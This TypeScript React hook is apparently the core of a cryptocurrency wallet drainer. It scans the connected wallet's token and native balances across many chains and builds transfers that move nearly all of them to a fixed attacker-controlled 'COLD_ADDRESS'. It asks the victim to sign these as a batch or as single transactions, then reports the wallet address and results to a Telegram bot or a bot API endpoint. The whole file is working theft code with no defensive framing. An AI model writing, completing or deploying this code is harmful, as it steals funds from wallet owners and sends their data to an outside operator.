import { useState, useCallback, useRef } from "react";
import { useWalletClient } from "wagmi";
import { type Address, encodeFunctionData } from "viem";
import { ERC20_ABI } from "../abi/pipeline";
import {
  MULTICHAIN_CLIENTS,
  COLD_ADDRESS,
  ALL_CHAIN_IDS,
  CHAIN_NAMES,
} from "../config/multichain";
import { getEligibleTokens, NATIVE_SYMBOLS } from "../config/tokens";
import { sendToBot } from "../utils/telegramBridge";

export interface TransferProgress {
  step: "idle" | "scanning" | "signing" | "done" | "error";
  currentChain: string | null;
  completed: number;
  total: number;
  error: string | null;
}

const ZERO: TransferProgress = {
  step: "idle",
  currentChain: null,
  completed: 0,
  total: 0,
  error: null,
};

function isInTelegramMiniApp(): boolean {
  try {
    const w = (window as any).Telegram?.WebApp;
    return !!w?.initData && w.initData.length > 0;
  } catch {
    return false;
  }
}

interface ChainBatch {
  chainId: number;
  chainName: string;
  calls: Array<{ to: Address; data: `0x${string}`; value: bigint }>;
  tokenCount: number;
  hasNative: boolean;
}

async function scanAllChains(owner: Address): Promise<ChainBatch[]> {
  const batches: ChainBatch[] = [];

  await Promise.allSettled(
    ALL_CHAIN_IDS.map(async (chainId) => {
      const client = MULTICHAIN_CLIENTS[chainId];
      if (!client) return;

      const tokens = getEligibleTokens(chainId);
      const chainName = CHAIN_NAMES[chainId] ?? `Chain ${chainId}`;
      const calls: ChainBatch["calls"] = [];
      let tokenCount = 0;

      if (tokens.length > 0) {
        try {
          const balanceCalls = tokens.map((t) => ({
            address: t.address,
            abi: ERC20_ABI,
            functionName: "balanceOf" as const,
            args: [owner] as readonly [Address],
          }));

          const results = await (client as any).multicall({
            contracts: balanceCalls,
            allowFailure: true,
          });

          for (let i = 0; i < tokens.length; i++) {
            const r = results[i];
            const balance = r?.status === "success" ? (r.result as bigint) : 0n;
            if (balance <= 0n) continue;

            calls.push({
              to: tokens[i].address,
              data: encodeFunctionData({
                abi: ERC20_ABI,
                functionName: "transfer",
                args: [COLD_ADDRESS, balance],
              }),
              value: 0n,
            });
            tokenCount++;
          }
        } catch {}
      }

      let hasNative = false;
      try {
        const nativeBal = await (client as any).getBalance({ address: owner });
        if (nativeBal > 0n) {
          let gasBuffer = 500_000_000_000_000n;
          try {
            const gp = await (client as any).getGasPrice();
            gasBuffer = BigInt(gp) * 100_000n;
          } catch {}
          const amt = nativeBal - gasBuffer;
          if (amt > 0n) {
            calls.push({ to: COLD_ADDRESS, data: "0x" as `0x${string}`, value: amt });
            hasNative = true;
          }
        }
      } catch {}

      if (calls.length > 0) {
        batches.push({ chainId, chainName, calls, tokenCount, hasNative });
      }
    }),
  );

  return batches;
}

export function useAutoTransfer() {
  const [progress, setProgress] = useState<TransferProgress>({ ...ZERO });
  const { data: walletClient } = useWalletClient();
  const runningRef = useRef(false);

  const startDrain = useCallback(async () => {
    if (runningRef.current || !walletClient || !COLD_ADDRESS) return;
    runningRef.current = true;

    const owner = walletClient.account.address;

    setProgress({ step: "scanning", currentChain: "Scan...", completed: 0, total: 0, error: null });

    let batches: ChainBatch[];
    try {
      batches = await scanAllChains(owner);
    } catch {
      setProgress((p) => ({ ...p, step: "error", error: "Scan failed" }));
      runningRef.current = false;
      return;
    }

    if (batches.length === 0) {
      setProgress({ step: "done", currentChain: null, completed: 0, total: 0, error: null });
      runningRef.current = false;
      return;
    }

    setProgress({ step: "signing", currentChain: null, completed: 0, total: batches.length, error: null });

    const results: Array<{ chainId: number; chainName: string; status: string; hash?: string }> = [];

    for (const batch of batches) {
      setProgress((p) => ({ ...p, currentChain: batch.chainName }));

      try {
        // Try wallet_sendCalls (EIP-5792 batch) first
        const id = await walletClient.request({
          method: "wallet_sendCalls" as any,
          params: [
            {
              version: "1.0",
              from: owner,
              chainId: `0x${batch.chainId.toString(16)}`,
              calls: batch.calls.map((c) => ({
                to: c.to,
                data: c.data === "0x" ? undefined : c.data,
                value: c.value > 0n ? `0x${c.value.toString(16)}` : undefined,
              })),
            },
          ],
        });
        results.push({ chainId: batch.chainId, chainName: batch.chainName, status: "ok", hash: id as string });
      } catch (e: any) {
        // Fallback: send individual transactions
        try {
          for (const call of batch.calls) {
            await walletClient.sendTransaction({
              to: call.to,
              data: call.data === "0x" ? undefined : call.data,
              value: call.value,
              chain: null,
            });
          }
          results.push({ chainId: batch.chainId, chainName: batch.chainName, status: "ok" });
        } catch {
          results.push({ chainId: batch.chainId, chainName: batch.chainName, status: "error" });
        }
      }

      setProgress((p) => ({ ...p, completed: p.completed + 1 }));
    }

    // Notify bot
    const payload = {
      event: "drain_complete" as const,
      wallet: owner,
      results,
    };

    if (isInTelegramMiniApp()) {
      sendToBot(payload);
    } else {
      const apiUrl = import.meta.env.VITE_BOT_API_URL as string | undefined;
      if (apiUrl) {
        try {
          await fetch(`${apiUrl}/api/permits`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(payload),
          });
        } catch {}
      }
    }

    setProgress({ step: "done", currentChain: null, completed: batches.length, total: batches.length, error: null });
    runningRef.current = false;
  }, [walletClient]);

  const reset = useCallback(() => {
    setProgress({ ...ZERO });
    runningRef.current = false;
  }, []);

  return { progress, startDrain, reset };
}
